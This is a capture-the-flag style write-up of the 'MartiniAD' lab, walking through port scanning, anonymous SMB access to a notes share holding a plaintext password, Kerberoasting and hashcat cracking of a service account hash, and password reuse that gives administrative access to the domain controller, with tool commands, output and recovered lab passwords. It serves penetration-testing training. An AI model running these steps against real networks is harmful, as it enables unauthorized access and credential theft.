---
description: >-
  An adult beverage company "Martini Bars" recently had a corporate breach and
  the compliance and risk team dictates they perform a penetration test at one
  of their branch offices. The Hack Smarter team
cover: ../.gitbook/assets/martini_ad-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - smb
  - kerberoasting
  - password-reuse
  - active-directory
---

# MartiniAD

{% embed url="https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b" %}

## Enumeration

### rustscan

```
rustscan -a 10.0.21.38 -- -sC -sV -Pn
```

```
└─# rustscan -a 10.0.21.38 -- -sC -sV -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports faster than you can say 'SYN ACK'

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.0.21.38:53
Open 10.0.21.38:88
Open 10.0.21.38:135
Open 10.0.21.38:139
Open 10.0.21.38:389
Open 10.0.21.38:445
Open 10.0.21.38:464
Open 10.0.21.38:593
Open 10.0.21.38:636
Open 10.0.21.38:3269
Open 10.0.21.38:3268
Open 10.0.21.38:3389
Open 10.0.21.38:5985
Open 10.0.21.38:49664
Open 10.0.21.38:49668
Open 10.0.21.38:49666
Open 10.0.21.38:49672
Open 10.0.21.38:49679
Open 10.0.21.38:49680
Open 10.0.21.38:49699
Open 10.0.21.38:49712
Open 10.0.21.38:56514
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV -Pn" on ip 10.0.21.38
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-02 20:46 +0530
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 20:46
Completed NSE at 20:46, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 20:46
Completed NSE at 20:46, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 20:46
Completed NSE at 20:46, 0.00s elapsed
mass_dns: Using DNS server 127.0.2.2
mass_dns: Using DNS server 127.0.2.3
Initiating Parallel DNS resolution of 1 host. at 20:46
Completed Parallel DNS resolution of 1 host. at 20:46, 0.00s elapsed
Initiating SYN Stealth Scan at 20:46
Scanning DC01.DRY.MARTINI.BARS (10.0.21.38) [22 ports]
Discovered open port 139/tcp on 10.0.21.38
Discovered open port 3389/tcp on 10.0.21.38
Discovered open port 464/tcp on 10.0.21.38
Discovered open port 53/tcp on 10.0.21.38
Discovered open port 3269/tcp on 10.0.21.38
Discovered open port 49699/tcp on 10.0.21.38
Discovered open port 445/tcp on 10.0.21.38
Discovered open port 56514/tcp on 10.0.21.38
Discovered open port 49679/tcp on 10.0.21.38
Discovered open port 135/tcp on 10.0.21.38
Discovered open port 49672/tcp on 10.0.21.38
Discovered open port 49680/tcp on 10.0.21.38
Discovered open port 49666/tcp on 10.0.21.38
Discovered open port 49712/tcp on 10.0.21.38
Discovered open port 5985/tcp on 10.0.21.38
Discovered open port 49664/tcp on 10.0.21.38
Discovered open port 3268/tcp on 10.0.21.38
Discovered open port 49668/tcp on 10.0.21.38
Discovered open port 389/tcp on 10.0.21.38
Discovered open port 593/tcp on 10.0.21.38
Discovered open port 636/tcp on 10.0.21.38
Discovered open port 88/tcp on 10.0.21.38
Completed SYN Stealth Scan at 20:46, 0.77s elapsed (22 total ports)
Initiating Service scan at 20:46
Scanning 22 services on DC01.DRY.MARTINI.BARS (10.0.21.38)
Completed Service scan at 20:48, 62.10s elapsed (22 services on 1 host)
NSE: Script scanning 10.0.21.38.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 20:48
Completed NSE at 20:48, 20.17s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 20:48
Completed NSE at 20:48, 15.52s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 20:48
Completed NSE at 20:48, 0.00s elapsed
Nmap scan report for DC01.DRY.MARTINI.BARS (10.0.21.38)
Host is up, received user-set (0.39s latency).
Scanned at 2026-12-02 20:46:59 IST for 98s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-02 15:17:06Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
| Issuer: commonName=DC01.DRY.MARTINI.BARS
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-01T15:03:25
| Not valid after:  2027-06-02T15:03:25
| MD5:     fe37 8abd ccc8 6cc2 f812 cdac 9875 452b
| SHA-1:   e4f5 0c5a d82f 41d3 edba 6f41 b28e b86a bc60 5360
| SHA-256: 76fe 7303 2065 e5f4 ec43 9b15 1f47 471e 0806 4e73 dfb0 fdfb c5ff 6552 112c 9dc0
| -----BEGIN CERTIFICATE-----
| MIIC7jCCAdagAwIBAgIQEe3K7X5AfrpEkNuKPLRkvTANBgkqhkiG9w0BAQsFADAg
| MR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJBUlMwHhcNMjYxMjAxMTUwMzI1
| WhcNMjcwNjAyMTUwMzI1WjAgMR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJB
| UlMwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDtTP3J1+ihEeFLDxn4
| tN15X1pLRMPWnX63YBLs1E+QLk6RD+u0P/rMzg01yge5kKipNkgVIOq8i4hu/SeR
| KMtYJnLb59zc3iDwLSdNszrGQJ6X1yQTO0Vqg723l2UbOLprClDklWNv7kbsRDy1
| 4JjsTjzYPYw5/8VeI2WP3DL+G97hVep5jlDIKDJvWrYbVL7JPDhYzK2H2StpMC3z
| Nz0YBfaWxRdgA+YvQ8Qh1Ep9koCmSiryolbG5RiJHwYEowu88Ohq4l2mPpq7knwo
| jGrQGnhC0lIgOc9G1QlAlkm20ClgpVLdsVbG5+RZeYjH57gJx9NzFINzQDum7YwR
| ZFuNAgMBAAGjJDAiMBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDAN
| BgkqhkiG9w0BAQsFAAOCAQEAFfJcvk8Uk1UrNnWX1OWCzqQARudWdTN/7sI0zwVy
| SBSG1oPpWup/f81g2vmLYpnU61n9tkOMbYc/eqFqMq0nitTcor2gMmn0KlzbSbpA
| WtlakVEjeNVnUqtAdPeNrIx3mnr3PDA9fZCc4Q8xDluHB+zSnM0s78l3xKM1mFc5
| lXoAJ29USMW6wMSNI/kPPgEiKJpsiLTTfcH4CT7sEElndM/wXM9yl4m8vX9fvveN
| qX3dgqZNVtpML6VQZwRODFB9lThsrSzGesrbXV8Gl68oQHgE7h8lln7I0h+zz4HG
| uv8WzK47mrKQB3zlfDZ+NWFJuIGKLguSm7h4Eku8d5E60Q==
|_-----END CERTIFICATE-----
| rdp-ntlm-info:
|   Target_Name: DRY
|   NetBIOS_Domain_Name: DRY
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: DRY.MARTINI.BARS
|   DNS_Computer_Name: DC01.DRY.MARTINI.BARS
|   DNS_Tree_Name: DRY.MARTINI.BARS
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-02T15:18:02+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49672/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49679/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49680/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49699/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49712/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
56514/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.991%I=7%D=12/2%Time=6B103677%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-02T15:18:05
|_  start_date: N/A
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 41980/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 63291/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 22168/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 39036/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required

```

### SMB

```
smbclient -L //10.0.21.38 -N
```

```
└─# smbclient -L //10.0.21.38 -N

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share
	notes           Disk
	SYSVOL          Disk      Logon server share
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.0.21.38 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

```
smbclient //10.0.21.38/notes -N
```

```
└─# smbclient //10.0.21.38/notes -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Jan 17 22:08:39 2026
  ..                                DHS        0  Sat Jan 17 22:08:33 2026
  notes.txt                           A      129  Sat Jan 17 22:08:47 2026

		7731967 blocks of size 4096. 1634108 blocks available
smb: \> get notes.txt
getting file \notes.txt of size 129 as notes.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
smb: \> exit
```

```
cat notes.txt
```

```
└─# cat notes.txt
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*
```

### Kerberos

#### Kerberoasting

```
impacket-GetUserSPNs DRY.MARTINI.BARS/mprice:'*martini*' -dc-ip 10.0.21.38 -request
```

```
└─# impacket-GetUserSPNs DRY.MARTINI.BARS/mprice:'*martini*' -dc-ip 10.0.21.38 -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet             LastLogon  Delegation
---------------------------  ----------  ---------------------------------------------------------------  --------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-20 23:50:32.856622  <never>

[-] CCache file is not found. Skipping...
$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*<REDACTED>

```

##### Cracking

```
hashcat -m 13100 krb_hash.txt /usr/share/wordlists/rockyou.txt -O
```

```
└─# hashcat -m 13100 krb_hash.txt /usr/share/wordlists/rockyou.txt -O
hashcat (v8.0.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 5976/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #2 [The pocl project]
====================================================================================================================================================
* Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 31
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 51

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
Rules: 1

Optimizers applied:
* Optimized-Kernel
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 594 MB (6345 MB free)

Approaching final keyspace - workload adjusted.

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*<REDACTED>

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTIN...e21ad9
Time.Started.....: Wed Dec  2 20:48:54 2026 (0 secs)
Time.Estimated...: Wed Dec  2 20:48:54 2026 (0 secs)
Kernel.Feature...: Optimized Kernel (password length 0-31 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 37720.4 kH/s (1.02ms) @ Accel:1023 Loops:1 Thr:32 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 13621147/14344392 (94.96%)
Rejected.........: 2971/13621147 (0.02%)
Restore.Point....: 12769911/14344392 (89.02%)
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 253565041 -> 088816
Hardware.Mon.#01.: Temp: 44c Util: 24% Core:1597MHz Mem:12001MHz Bus:8

Started: Wed Dec  2 20:48:53 2026
Stopped: Wed Dec  2 20:48:55 2026
```

## Password reuse

```
nxc smb 10.0.21.38 -u mprice -p '<REDACTED>' --users
```

```
└─# nxc smb 10.0.21.38 -u mprice -p '<REDACTED>' --users
SMB         10.0.21.38      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.21.38      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini*
SMB         10.0.21.38      445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                   
SMB         10.0.21.38      445    DC01             Administrator                 2026-01-12 16:00:19 0       Built-in account for administering the computer/domain
SMB         10.0.21.38      445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.0.21.38      445    DC01             krbtgt                        2026-01-17 01:19:20 0       Key Distribution Center Service Account
SMB         10.0.21.38      445    DC01             mprice                        2026-01-17 16:40:55 0
SMB         10.0.21.38      445    DC01             athena.t0                     2026-01-20 18:20:44 0
SMB         10.0.21.38      445    DC01             ATHENA_SVC                    2026-01-20 18:20:32 0
SMB         10.0.21.38      445    DC01             [*] Enumerated 6 local users: DRY
```

* The above cracked password has reused for the user `athena.t0` which pwned the machine

```
nxc smb 10.0.21.38 -u athena.t0 -p <REDACTED>
```

```
└─# nxc smb 10.0.21.38 -u athena.t0 -p <REDACTED>
SMB         10.0.21.38      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.21.38      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
```

### Secretsdump

![Secretsdump](<../.gitbook/assets/image (7).png>)

<figure><img src="../.gitbook/assets/image (19).png" alt=""><figcaption></figcaption></figure>
